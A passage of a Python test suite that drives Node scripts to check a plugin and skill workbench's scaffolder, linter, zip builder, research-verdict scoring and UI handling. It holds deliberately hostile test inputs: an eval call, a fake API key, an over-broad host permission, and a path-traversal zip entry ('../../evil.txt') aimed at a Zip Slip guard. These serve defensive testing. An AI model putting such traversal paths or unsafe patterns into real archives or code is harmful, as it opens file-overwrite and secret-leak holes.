            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(plug_path))}, 'utf8'), ctx);\n"
            "const C = ctx.RBBStudioCore;\n"
            "const P = ctx.RBBPluginWorkbench;\n"
            "const allOk = P.ARCHETYPES.every(a => {\n"
            "  const sc = P.scaffold({ name: 'Demo Plugin', archetype: a.id, goal: 'Zero dep plugin' });\n"
            "  return P.lint(sc.files, { strict: true }).ok && P.runSandbox(sc.files, { strict: true }).ok;\n"
            "});\n"
            "const mcp = P.scaffold({ name: 'Repo Helper', archetype: 'mcp-plugin', goal: 'Expose stdio tools' });\n"
            "const badMv2 = P.lint({ 'manifest.json': JSON.stringify({ manifest_version: 2, name: 'x', version: '0.1.0', host_permissions: ['<all_urls>'] }), 'popup.html': '<html/>', 'popup.js': 'eval(1); const k=\"sk-123456789012345678901234\";' }, { archetype: 'chrome-mv3', strict: true });\n"
            "const fixedMv2 = P.autoFix({ 'manifest.json': '{\"manifest_version\":2,\"name\":\"x\",\"version\":\"0.1.0\"}' }, { archetype: 'chrome-mv3' });\n"
            "const zipBytes = Array.from(C.createZipBytes(P.buildZipFiles(mcp.slug, mcp.files)));\n"
            "process.stdout.write(JSON.stringify({\n"
            "  archetypes: P.ARCHETYPES.map(a => a.id),\n"
            "  allOk,\n"
            "  badCodes: badMv2.issues.map(i => i.code).sort(),\n"
            "  fixedMv: JSON.parse(fixedMv2.files['manifest.json']).manifest_version,\n"
            "  zipBytes\n"
            "}));\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertEqual(
            res["archetypes"],
            [
                "dsh-plugin",
                "mcp-plugin",
                "vscode-extension",
                "obsidian-plugin",
                "chrome-mv3",
                "dify-coze-tool",
                "raycast-extension",
                "claude-desktop-mcpb",
            ],
        )
        self.assertTrue(res["allOk"])
        self.assertIn("OVERBROAD_HOST_PERMISSION", res["badCodes"])
        self.assertIn("HARDCODED_SECRET", res["badCodes"])
        self.assertIn("UNSAFE_EVAL", res["badCodes"])
        self.assertEqual(res["fixedMv"], 3)

        with zipfile.ZipFile(io.BytesIO(bytes(res["zipBytes"])), "r") as zf:
            self.assertIsNone(zf.testzip())
            names = set(zf.namelist())
            self.assertIn("repo-helper/server.py", names)
            self.assertIn("repo-helper/mcp.config.json", names)

    def test_browser_research_js_runtime_contracts(self):
        res_path = WEB_DIR / "assets" / "browser-research.js"
        text = res_path.read_text(encoding="utf-8")
        for symbol in (
            "RBBBrowserResearch",
            "buildManualChecklist",
            "scoreCandidate",
            "decideVerdict",
            "buildVerdictMarkdown",
            "parseVerdictMarkdown",
            "runResearch",
            "recheckVerdictMarkdown",
        ):
            self.assertIn(symbol, text)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { URL, encodeURIComponent, fetch: () => { throw new Error('network on load forbidden'); } };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(res_path))}, 'utf8'), ctx);\n"
            "const R = ctx.RBBBrowserResearch;\n"
            "(async () => {\n"
            "  const links = R.buildManualChecklist('markdown table formatter');\n"
            "  const mockFetch = async (url) => {\n"
            "    if (url.includes('/search/repositories')) {\n"
            "      return { ok: true, status: 200, json: async () => ({ items: [{ full_name: 'demo/md-table', html_url: 'https://github.com/demo/md-table', description: 'markdown table formatter', stargazers_count: 850, pushed_at: new Date().toISOString(), license: { spdx_id: 'MIT' }, open_issues_count: 5, has_issues: true, archived: false }] }) };\n"
            "    }\n"
            "    if (url.includes('registry.npmjs.org')) {\n"
            "      return { ok: true, status: 200, json: async () => ({ objects: [{ package: { name: 'md-table', version: '1.0.0', description: 'table' } }] }) };\n"
            "    }\n"
            "    if (url.includes('hn.algolia.com')) {\n"
            "      return { ok: true, status: 200, json: async () => ({ hits: [{ title: 'Show HN: md-table', objectID: '1', url: 'https://example.com' }] }) };\n"
            "    }\n"
            "    if (url.includes('/search/issues')) {\n"
            "      return { ok: false, status: 403, json: async () => ({ message: 'rate limited' }) };\n"
            "    }\n"
            "    if (url.includes('/repos/demo/md-table')) {\n"
            "      return { ok: true, status: 200, json: async () => ({ full_name: 'demo/md-table', stargazers_count: 900, pushed_at: new Date().toISOString(), archived: false }) };\n"
            "    }\n"
            "    return { ok: false, status: 404, json: async () => ({}) };\n"
            "  };\n"
            "  const res = await R.runResearch('markdown table formatter', { limit: 5, fetchImpl: mockFetch });\n"
            "  const parsed = R.parseVerdictMarkdown(res.verdict_md);\n"
            "  const recheck = await R.recheckVerdictMarkdown(res.verdict_md, { fetchImpl: mockFetch });\n"
            "  const failFetch = async (url) => {\n"
            "    if (url.includes('/search/repositories')) return { ok: false, status: 403, json: async () => ({ message: 'rate limited' }) };\n"
            "    return { ok: false, status: 503, json: async () => ({}) };\n"
            "  };\n"
            "  const failRes = await R.runResearch('markdown table formatter', { limit: 5, fetchImpl: failFetch });\n"
            "  const licensedCand = R.scoreCandidate({ full_name: 'a/licensed', description: 'markdown table formatter', stargazers_count: 50, pushed_at: new Date().toISOString(), license: { spdx_id: 'MIT' }, code_inspected: true, gate: 'green' }, 'markdown table formatter');\n"
            "  const unlicensedCand = R.scoreCandidate({ full_name: 'b/unlicensed', description: 'markdown table formatter', stargazers_count: 5000, pushed_at: new Date().toISOString(), license: null }, 'markdown table formatter');\n"
            "  const joinVerdict = R.decideVerdict([unlicensedCand, licensedCand], 'markdown table formatter');\n"
            "  const lowFitGreen = R.scoreCandidate({ full_name: 'c/unrelated', description: 'unrelated', stargazers_count: 9000, pushed_at: new Date().toISOString(), license: { spdx_id: 'MIT' }, has_issues: true, prs_welcome: true, code_inspected: true, gate: 'green' }, 'markdown table formatter');\n"
            "  const lowFitVerdict = R.decideVerdict([lowFitGreen], 'markdown table formatter');\n"
            "  process.stdout.write(JSON.stringify({\n"
            "    checklistCount: links.length,\n"
            "    verdict: res.verdict,\n"
            "    candCount: res.candidates.length,\n"
            "    topGate: res.candidates[0] ? res.candidates[0].gate : null,\n"
            "    topScores: res.candidates[0] ? res.candidates[0].scores : null,\n"
            "    roundTripVerdict: parsed ? parsed.verdict : null,\n"
            "    recheckOk: recheck.ok,\n"
            "    recheckCount: recheck.items.length,\n"
            "    failVerdict: failRes.verdict,\n"
            "    failChecklistCount: failRes.manual_checklist.length,\n"
            "    joinVerdict: joinVerdict.verdict,\n"
            "    joinReason: joinVerdict.reason,\n"
            "    lowFitVerdict: lowFitVerdict.verdict\n"
            "  }));\n"
            "})().catch(err => { console.error(err); process.exit(1); });\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertEqual(res["checklistCount"], 7)
        self.assertEqual(res["verdict"], "Unverified")
        self.assertNotIn('"Use"', text)
        self.assertIn(res["verdict"], {"Join", "Extend", "Fork", "Build", "Unverified"})
        self.assertEqual(res["candCount"], 1)
        self.assertEqual(res["topGate"], "unavailable")
        for dim, val in res["topScores"].items():
            self.assertGreaterEqual(val, 0, dim)
            self.assertLessEqual(val, 2, dim)
        self.assertEqual(res["roundTripVerdict"], res["verdict"])
        self.assertTrue(res["recheckOk"])
        self.assertEqual(res["recheckCount"], 1)
        self.assertEqual(res["failVerdict"], "Unverified")
        self.assertEqual(res["failChecklistCount"], 7)
        self.assertEqual(res["joinVerdict"], "Join")
        self.assertIn("a/licensed", res["joinReason"])
        self.assertEqual(res["lowFitVerdict"], "Build")

    def test_v131_audit_browser_research_and_skill_regressions(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        skill_path = WEB_DIR / "assets" / "wb-skill.js"
        res_path = WEB_DIR / "assets" / "browser-research.js"

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { URL, encodeURIComponent, TextEncoder, Uint8Array, Uint32Array, DataView, Blob };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(skill_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(res_path))}, 'utf8'), ctx);\n"
            "const R = ctx.RBBBrowserResearch;\n"
            "const S = ctx.RBBSkillWorkbench;\n"
            "(async () => {\n"
            "  // A1: empty candidates verdict gating\n"
            "  const emptyDefault = R.decideVerdict([], 'pomodoro timer');\n"
            "  const emptyComplete = R.decideVerdict([], 'pomodoro timer', { searchComplete: true, searchFailed: false, rounds: { github: { status: 'ok' } } });\n"
            "  const emptyWarn = R.decideVerdict([], 'pomodoro timer', { searchComplete: true, searchFailed: false, warnings: ['round2:npm: timeout'] });\n"
            "  const unlicensed = R.scoreCandidate({ full_name: 'x/nolicense', description: 'pomodoro timer', stargazers_count: 100, pushed_at: new Date().toISOString(), license: null }, 'pomodoro timer');\n"
            "  const nonEmptyWarn = R.decideVerdict([unlicensed], 'pomodoro timer', { warnings: ['round3:github_issues: HTTP 403'] });\n"
            "  const nonEmptyFailed = R.decideVerdict([unlicensed], 'pomodoro timer', { searchFailed: true });\n"
            "  const nonEmptyIncomplete = R.decideVerdict([unlicensed], 'pomodoro timer', { searchComplete: false });\n"
            "\n"
            "  // A2: CJK query against pure English repo + mixed CJK+ASCII (DEFECT 2.2)\n"
            "  const cjkScored = R.scoreCandidate({ full_name: 'org/pomodoro-cli', description: 'Command-line pomodoro timer', topics: ['cli', 'timer'], stargazers_count: 400, pushed_at: new Date().toISOString(), license: { spdx_id: 'MIT' }, has_issues: true, allow_forking: true }, '帮我做一个番茄钟');\n"
            "  const cjkVerdict = R.decideVerdict([cjkScored], '帮我做一个番茄钟');\n"
            "  const mixedUnmatched = R.scoreCandidate({ full_name: 'org/table-generator', description: 'table generator', license: { spdx_id: 'MIT' }, pushed_at: new Date().toISOString() }, '做一个 markdown 表格工具');\n"
            "  const mixedUnmatchedVerdict = R.decideVerdict([mixedUnmatched], '做一个 markdown 表格工具');\n"
            "  const mixedMatched = R.scoreCandidate({ full_name: 'org/markdown-table', description: 'markdown table formatter', license: { spdx_id: 'MIT' }, pushed_at: new Date().toISOString() }, '做一个 markdown 表格工具');\n"
            "  const archivedCand = R.scoreCandidate({ full_name: 'org/old-md', description: 'markdown table', license: { spdx_id: 'MIT' }, archived: true }, 'markdown table');\n"
            "  const missingCountsCand = R.scoreCandidate({ full_name: 'org/minimal' }, 'minimal');\n"
            "\n"
            "  // A3: ranking high-star irrelevant (fit=0) loses to smaller relevant (fit=2)\n"
            "  const bigIrrel = R.scoreCandidate({ full_name: 'big/unrelated', description: 'unrelated framework', stargazers_count: 50000, pushed_at: new Date().toISOString(), license: { spdx_id: 'MIT' }, code_inspected: true, gate: 'green' }, 'pomodoro timer');\n"
            "  const smallRel = R.scoreCandidate({ full_name: 'small/pomodoro', description: 'pomodoro timer cli', stargazers_count: 35, pushed_at: new Date().toISOString(), license: { spdx_id: 'MIT' }, code_inspected: true, gate: 'green' }, 'pomodoro timer');\n"
            "  const rankedVerdict = R.decideVerdict([bigIrrel, smallRel], 'pomodoro timer');\n"
            "\n"
            "  // DEFECT 2.5 & 3.1: queries in buildVerdictMarkdown & partial failure in recheckVerdictMarkdown\n"
            "  const builtMd = R.buildVerdictMarkdown({ need: 'markdown', queries: ['markdown', 'markdown alternative'], verdict: 'Unverified', reason: 'audit needed', next_action: { kind: 'audit', text: 'inspect' }, candidates: [mixedMatched] });\n"
            "  const parsedBuilt = R.parseVerdictMarkdown(builtMd);\n"
            "  const partialRecheckMd = R.buildVerdictMarkdown({ need: 'markdown', verdict: 'Unverified', reason: 'r', next_action: { kind: 'a', text: 'b' }, candidates: [{ repo: 'ok/repo', stars: 10, pushed_at: '2026-01-01T00:00:00Z' }, { repo: 'fail/repo', stars: 5, pushed_at: '2026-01-01T00:00:00Z' }] });\n"
            "  const partialRecheck = await R.recheckVerdictMarkdown(partialRecheckMd, {\n"
            "    fetchImpl: async (url) => url.includes('ok/repo')\n"
            "      ? { ok: true, status: 200, json: async () => ({ stargazers_count: 10, pushed_at: new Date().toISOString(), archived: false }) }\n"
            "      : { ok: false, status: 403, json: async () => ({}) }\n"
            "  });\n"
            "\n"
            "  // DEFECT 6.4: wb-skill.js lint accepts quoted name\n"
            "  const quotedLint = S.lint({ 'SKILL.md': '---\\nname: \"my-skill\"\\nlicense: MIT\\ndescription: Quoted name test\\n---\\n# my-skill\\n' }, { strict: true });\n"
            "\n"
            "  // B7: stopword 'to' does NOT match 'tool'; prs_welcome is 'unavailable'\n"
            "  const stopwordCand = R.scoreCandidate({ full_name: 'org/dev-tool', description: 'A tool for developers', stargazers_count: 300, pushed_at: new Date().toISOString(), license: { spdx_id: 'MIT' }, has_issues: true, allow_forking: true }, 'to');\n"
            "  const searchModeMock = async (url) => {\n"
            "    if (url.includes('/search/repositories')) {\n"
            "      return { ok: true, status: 200, json: async () => ({ items: [{ full_name: 'org/dev-tool', description: 'A tool for developers', stargazers_count: 300, pushed_at: new Date().toISOString(), license: { spdx_id: 'MIT' }, has_issues: true, allow_forking: true }] }) };\n"
            "    }\n"
            "    return { ok: true, status: 200, json: async () => ({ objects: [], hits: [], items: [] }) };\n"
            "  };\n"
            "  const searchModeRes = await R.runResearch('dev', { limit: 3, fetchImpl: searchModeMock });\n"
            "\n"
            "  // B6: top licensed candidate with gate === 'unavailable' and total < 8 -> Unverified\n"
            "  const lowScoreGateUnknown = R.scoreCandidate({ full_name: 'org/tiny-pomodoro', description: 'pomodoro', stargazers_count: 5, pushed_at: '2020-01-01T00:00:00Z', license: { spdx_id: 'MIT' } }, 'pomodoro');\n"
            "  const b6Verdict = R.decideVerdict([lowScoreGateUnknown], 'pomodoro');\n"
            "\n"
            "  // 轻 / B1: cross-format parseVerdictMarkdown for <!-- RBB:VERDICT:BEGIN --> JSON fence\n"
            "  const fencedMd = '# Verdict\\n\\n<!-- RBB:VERDICT:BEGIN -->\\n```json\\n{\"version\":1,\"verdict\":\"Join\",\"candidates\":[{\"repo\":\"demo/repo\"}]}\\n```\\n<!-- RBB:VERDICT:END -->\\n';\n"
            "  const parsedFenced = R.parseVerdictMarkdown(fencedMd);\n"
            "  const serverMarkerMd = '<!-- RBB:VERDICT:JSON:BEGIN\\n{\"version\":1,\"verdict\":\"Extend\",\"candidates\":[]}\\nRBB:VERDICT:JSON:END -->';\n"
            "  const parsedServerMarker = R.parseVerdictMarkdown(serverMarkerMd);\n"
            "\n"
            "  // #6: wb-skill.js truncating an unmarked skill sets budget.ok === false and truncated === true\n"
            "  const unmarkedSkill = '---\\nname: unmarked-skill\\nlicense: MIT\\ndescription: Short desc\\n---\\n\\n# Unmarked\\n\\n' + 'Body rule line without markers.\\n'.repeat(30);\n"
            "  const compiledUnmarked = S.compileForHost(unmarkedSkill, { slug: 'chatgpt', name: 'ChatGPT', variant: 'chat_prompt', target: 'Custom Instructions', budget: { unit: 'chars', field: 'file', limit: 150 } });\n"
            "\n"
            "  process.stdout.write(JSON.stringify({\n"
            "    emptyDefault: emptyDefault.verdict,\n"
            "    emptyComplete: emptyComplete.verdict,\n"
            "    emptyWarn: emptyWarn.verdict,\n"
            "    nonEmptyWarn: nonEmptyWarn.verdict,\n"
            "    nonEmptyFailed: nonEmptyFailed.verdict,\n"
            "    nonEmptyIncomplete: nonEmptyIncomplete.verdict,\n"
            "    cjkFitStatus: cjkScored.fit_status,\n"
            "    cjkFitScore: cjkScored.scores.fit,\n"
            "    cjkEvidence: cjkScored.evidence,\n"
            "    cjkVerdict: cjkVerdict.verdict,\n"
            "    mixedUnmatchedFit: mixedUnmatched.scores.fit,\n"
            "    mixedUnmatchedVerdict: mixedUnmatchedVerdict.verdict,\n"
            "    mixedMatchedFit: mixedMatched.scores.fit,\n"
            "    archivedGate: archivedCand.gate,\n"
            "    missingStars: missingCountsCand.stars,\n"
            "    missingOpenIssues: missingCountsCand.open_issues,\n"
            "    parsedBuiltQueries: parsedBuilt ? parsedBuilt.queries : null,\n"
            "    partialRecheckUnavailable: partialRecheck.unavailable,\n"
            "    quotedLintOk: quotedLint.ok,\n"
            "    rankedVerdict: rankedVerdict.verdict,\n"
            "    rankedReason: rankedVerdict.reason,\n"
            "    stopwordFit: stopwordCand.scores.fit,\n"
            "    stopwordPrsWelcome: stopwordCand.prs_welcome,\n"
            "    searchPrsWelcome: searchModeRes.candidates[0].prs_welcome,\n"
            "    b6Verdict: b6Verdict.verdict,\n"
            "    parsedFencedVerdict: parsedFenced ? parsedFenced.verdict : null,\n"
            "    parsedFencedRepo: parsedFenced && parsedFenced.candidates[0] ? parsedFenced.candidates[0].repo : null,\n"
            "    parsedServerVerdict: parsedServerMarker ? parsedServerMarker.verdict : null,\n"
            "    unmarkedBudgetOk: compiledUnmarked.budget.ok,\n"
            "    unmarkedTruncated: compiledUnmarked.truncated\n"
            "  }));\n"
            "})().catch(err => { console.error(err); process.exit(1); });\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertEqual(res["emptyDefault"], "Unverified")
        self.assertEqual(res["emptyComplete"], "Build")
        self.assertEqual(res["emptyWarn"], "Unverified")
        self.assertEqual(res["nonEmptyWarn"], "Unverified")
        self.assertEqual(res["nonEmptyFailed"], "Unverified")
        self.assertEqual(res["nonEmptyIncomplete"], "Unverified")
        self.assertEqual(res["cjkFitStatus"], "unavailable")
        self.assertEqual(res["cjkFitScore"], "unavailable")
        self.assertIsInstance(res["cjkEvidence"], dict)
        self.assertIn("unavailable: 中文需求对比纯英文仓库，请人工核对匹配度", res["cjkEvidence"]["fit"])
        self.assertEqual(res["cjkVerdict"], "Unverified")
        self.assertEqual(res["mixedUnmatchedFit"], "unavailable")
        self.assertEqual(res["mixedUnmatchedVerdict"], "Unverified")
        self.assertEqual(res["mixedMatchedFit"], 2)
        self.assertEqual(res["archivedGate"], "red")
        self.assertEqual(res["missingStars"], "unavailable")
        self.assertEqual(res["missingOpenIssues"], "unavailable")
        self.assertEqual(res["parsedBuiltQueries"], ["markdown", "markdown alternative"])
        self.assertTrue(res["partialRecheckUnavailable"])
        self.assertTrue(res["quotedLintOk"])
        self.assertEqual(res["rankedVerdict"], "Join")
        self.assertIn("small/pomodoro", res["rankedReason"])
        self.assertEqual(res["stopwordFit"], 0)
        self.assertEqual(res["stopwordPrsWelcome"], "unavailable")
        self.assertEqual(res["searchPrsWelcome"], "unavailable")
        self.assertEqual(res["b6Verdict"], "Unverified")
        self.assertEqual(res["parsedFencedVerdict"], "Join")
        self.assertEqual(res["parsedFencedRepo"], "demo/repo")
        self.assertEqual(res["parsedServerVerdict"], "Extend")
        self.assertFalse(res["unmarkedBudgetOk"])
        self.assertTrue(res["unmarkedTruncated"])

    def test_v131_audit_evidence_ui_and_workshop_regressions(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        skill_path = WEB_DIR / "assets" / "wb-skill.js"
        ui_path = WEB_DIR / "assets" / "wb-ui.js"
        plug_path = WEB_DIR / "assets" / "wb-plugin.js"
        ev_ui_path = WEB_DIR / "assets" / "evidence-ui.js"
        ws_path = WEB_DIR / "assets" / "workshop.js"
        showcases_path = WEB_DIR / "assets" / "workshop-showcases.js"

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "function makeMockDom() {\n"
            "  const els = {};\n"
            "  function getEl(id) {\n"
            "    if (!els[id]) {\n"
            "      const listeners = {};\n"
            "      els[id] = {\n"
            "        id, value: '', textContent: '', innerHTML: '', disabled: false, checked: false, hidden: false,\n"
            "        style: {}, className: '',\n"
            "        classList: { toggle: () => {}, add: () => {}, remove: () => {} },\n"
            "        setAttribute: () => {}, getAttribute: () => '',\n"
            "        addEventListener: (ev, fn) => { (listeners[ev] = listeners[ev] || []).push(fn); },\n"
            "        click: () => Promise.all((listeners.click || []).map(fn => fn({ target: els[id] })))\n"
            "      };\n"
            "    }\n"
            "    return els[id];\n"
            "  }\n"
            "  return { els, getEl };\n"
            "}\n"
            "(async () => {\n"
            "  // 1. evidence-ui.js A1 & B1\n"
            "  const dom1 = makeMockDom();\n"
            "  const verdictPayloads = [];\n"
            "  const evCtx = {\n"
            "    URL, encodeURIComponent, setTimeout, clearTimeout,\n"
            "    document: { getElementById: dom1.getEl, createElement: () => dom1.getEl('tmp'), body: { appendChild: () => {}, removeChild: () => {} } },\n"
            "    navigator: {},\n"
            "    fetch: async (url, init) => {\n"
            "      if (url === '/api/research') {\n"
            "        return { ok: true, status: 200, json: async () => ({ candidates: [], queries: ['q'], search_complete: false, search_failed: true, warnings: ['round1:github: 403'] }) };\n"
            "      }\n"
            "      if (url === '/api/verdict') {\n"
            "        verdictPayloads.push(JSON.parse(init.body));\n"
            "        return { ok: true, status: 200, json: async () => ({ verdict: 'Unverified', reason: 'rate limited', next_action: { kind: 'manual', text: 'check' }, markdown: '' }) };\n"
            "      }\n"
            "      if (url === '/api/recheck') {\n"
            "        const parsedBody = init && init.body ? JSON.parse(init.body) : {};\n"
            "        if (parsedBody.markdown && parsedBody.markdown.includes('\"candidates\":[]')) {\n"
            "          return { ok: true, status: 200, json: async () => ({ stale: false, unavailable: false, candidates: [] }) };\n"
            "        }\n"
            "        return { ok: true, status: 200, json: async () => ({ stale: false, unavailable: true, candidates: [{ repo: 'a/b', status: 'unavailable', reason: 'rate limited' }] }) };\n"
            "      }\n"
            "      return { ok: false, status: 404, json: async () => ({}) };\n"
            "    }\n"
            "  };\n"
            "  evCtx.window = evCtx; evCtx.globalThis = evCtx;\n"
            "  evCtx.location = { protocol: 'http:', hostname: '127.0.0.1', origin: 'http://127.0.0.1:8787' };\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(ev_ui_path))}, 'utf8'), evCtx);\n"
            "  dom1.getEl('need-input').value = 'pomodoro';\n"
            "  await dom1.getEl('btn-discover').click();\n"
            "  await new Promise(r => setTimeout(r, 20));\n"
            "  dom1.getEl('recheck-input').value = '<!-- RBB:VERDICT:JSON {\"candidates\":[{\"repo\":\"a/b\"}]} -->';\n"
            "  await dom1.getEl('btn-recheck').click();\n"
            "  await new Promise(r => setTimeout(r, 20));\n"
            "  const recheckHtml = dom1.getEl('recheck-output').innerHTML;\n"
            "  dom1.getEl('recheck-input').value = '<!-- RBB:VERDICT:JSON {\"candidates\":[]} -->';\n"
            "  await dom1.getEl('btn-recheck').click();\n"
            "  await new Promise(r => setTimeout(r, 20));\n"
            "  const recheckZeroHtml = dom1.getEl('recheck-output').innerHTML;\n"
            "\n"
            "  // 1b. evidence-ui.js browser-direct partial unavailable\n"
            "  const dom1b = makeMockDom();\n"
            "  const evBrowserCtx = {\n"
            "    URL, encodeURIComponent, setTimeout, clearTimeout,\n"
            "    RBBBrowserResearch: {\n"
            "      recheckVerdictMarkdown: async () => ({ ok: true, generated_at: '2026-12-27T00:00:00Z', items: [{ repo: 'a/b', status: 'fresh' }, { repo: 'c/d', status: 'unavailable', note: 'HTTP 403' }] })\n"
            "    },\n"
            "    document: { getElementById: dom1b.getEl, createElement: () => dom1b.getEl('tmp'), body: { appendChild: () => {}, removeChild: () => {} } },\n"
            "    navigator: {},\n"
            "    fetch: async () => ({ ok: false, status: 404, json: async () => ({}) })\n"
            "  };\n"
            "  evBrowserCtx.window = evBrowserCtx; evBrowserCtx.globalThis = evBrowserCtx;\n"
            "  evBrowserCtx.location = { protocol: 'file:', hostname: '' };\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(ev_ui_path))}, 'utf8'), evBrowserCtx);\n"
            "  dom1b.getEl('recheck-input').value = '<!-- RBB:VERDICT:JSON {\"candidates\":[{\"repo\":\"a/b\"},{\"repo\":\"c/d\"}]} -->';\n"
            "  await dom1b.getEl('btn-recheck').click();\n"
            "  await new Promise(r => setTimeout(r, 20));\n"
            "  const browserPartialRecheckHtml = dom1b.getEl('recheck-output').innerHTML;\n"
            "\n"
            "  // 2. workshop.js B8\n"
            "  const dom2 = makeMockDom();\n"
            "  let packMode = 'over_budget';\n"
            "  const wsCtx = {\n"
            "    URL, encodeURIComponent, TextEncoder, Uint8Array, Uint32Array, DataView, Blob, setTimeout, clearTimeout,\n"
            "    HOSTS: [{ slug: 'chatgpt', name: 'ChatGPT', class: 'C', variant: 'chat_prompt', target: 'Custom Instructions', budget: { unit: 'chars', field: 'file', limit: 1500 } }],\n"
            "    document: {\n"
            "      documentElement: { setAttribute: () => {} },\n"
            "      getElementById: dom2.getEl,\n"
            "      querySelectorAll: () => [],\n"
            "      addEventListener: () => {}\n"
            "    },\n"
            "    fetch: async (url) => {\n"
            "      if (url === '/api/health') return { ok: true, status: 200, json: async () => ({ ok: true }) };\n"
            "      if (url === '/api/workshop/check') {\n"
            "        return { ok: false, status: 400, json: async () => ({ error: 'bad check payload' }) };\n"
            "      }\n"
            "      if (url === '/api/workshop/pack') {\n"
            "        if (packMode === 'over_budget') {\n"
            "          return {\n"
            "            ok: true, status: 200,\n"
            "            json: async () => ({\n"
            "              manifest: { entries: [{ host: 'chatgpt', target: 'Custom Instructions', path: 'chatgpt/chat_prompt.md', bytes: 1800, sha256: 'abc', budget: { ok: false }, guardrail_overflow: true, truncated: true }] },\n"
            "              files: { 'chatgpt/chat_prompt.md': 'trimmed' }\n"
            "            })\n"
            "          };\n"
            "        }\n"
            "        return { ok: false, status: 400, json: async () => ({ error: 'invalid skill_md frontmatter' }) };\n"
            "      }\n"
            "      return { ok: false, status: 404, json: async () => ({}) };\n"
            "    }\n"
            "  };\n"
            "  wsCtx.window = wsCtx; wsCtx.globalThis = wsCtx;\n"
            "  wsCtx.location = { protocol: 'http:', hostname: '127.0.0.1', origin: 'http://127.0.0.1:8787' };\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), wsCtx);\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(skill_path))}, 'utf8'), wsCtx);\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(ui_path))}, 'utf8'), wsCtx);\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(plug_path))}, 'utf8'), wsCtx);\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(showcases_path))}, 'utf8'), wsCtx);\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(ws_path))}, 'utf8'), wsCtx);\n"
            "  await new Promise(r => setTimeout(r, 20));\n"
            "  dom2.getEl('ws-target-host').value = 'chatgpt';\n"
            "  await dom2.getEl('ws-pack').click();\n"
            "  await new Promise(r => setTimeout(r, 20));\n"
            "  const overBudgetHtml = dom2.getEl('ws-pack-output').innerHTML;\n"
            "  packMode = 'error';\n"
            "  await dom2.getEl('ws-pack').click();\n"
            "  await new Promise(r => setTimeout(r, 20));\n"
            "  const errHtml = dom2.getEl('ws-pack-output').innerHTML;\n"
            "  const errDownloadDisabled = dom2.getEl('ws-download-packed').disabled;\n"
            "  await dom2.getEl('ws-check').click();\n"
            "  await new Promise(r => setTimeout(r, 20));\n"
            "  const checkFallbackHtml = dom2.getEl('ws-check-output').innerHTML;\n"
            "\n"
            "  process.stdout.write(JSON.stringify({\n"
            "    verdictPayload: verdictPayloads[0] || null,\n"
            "    recheckHtml,\n"
            "    recheckZeroHtml,\n"
            "    browserPartialRecheckHtml,\n"
            "    overBudgetHtml,\n"
            "    errHtml,\n"
            "    errDownloadDisabled,\n"
            "    checkFallbackHtml\n"
            "  }));\n"
            "})().catch(err => { console.error(err); process.exit(1); });\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        vp = res["verdictPayload"]
        self.assertIsNotNone(vp)
        self.assertFalse(vp["search_complete"])
        self.assertTrue(vp["search_failed"])
        self.assertEqual(vp["warnings"], ["round1:github: 403"])
        self.assertIn("无法复核（限流或网络不可用）", res["recheckHtml"])
        self.assertNotIn("仍为最新", res["recheckHtml"])
        self.assertIn("无候选可复核", res["recheckZeroHtml"])
        self.assertNotIn("仍为最新", res["recheckZeroHtml"])
        self.assertIn("无法复核（限流或网络不可用）", res["browserPartialRecheckHtml"])
        self.assertIn("OVER BUDGET", res["overBudgetHtml"])
        self.assertIn("护栏超限", res["overBudgetHtml"])
        self.assertIn("invalid skill_md frontmatter", res["errHtml"])
        self.assertTrue(res["errDownloadDisabled"])
        self.assertIn("errors=0", res["checkFallbackHtml"])
        self.assertNotIn("errors=undefined", res["checkFallbackHtml"])

    def test_audit_fixes_studio_core_wb_plugin_and_compare(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        plug_path = WEB_DIR / "assets" / "wb-plugin.js"
        hosts_path = WEB_DIR / "assets" / "hosts.js"
        cmp_path = WEB_DIR / "assets" / "compare.js"

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { TextEncoder, Uint8Array, Uint32Array, DataView, Blob };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(plug_path))}, 'utf8'), ctx);\n"
            "const C = ctx.RBBStudioCore;\n"
            "const P = ctx.RBBPluginWorkbench;\n"
            "\n"
            "// 1. studio-core.js Zip Slip guard\n"
            "const unsafeZipBytes = Array.from(C.createZipBytes({\n"
            "  'demo/../../evil.txt': 'pwn',\n"
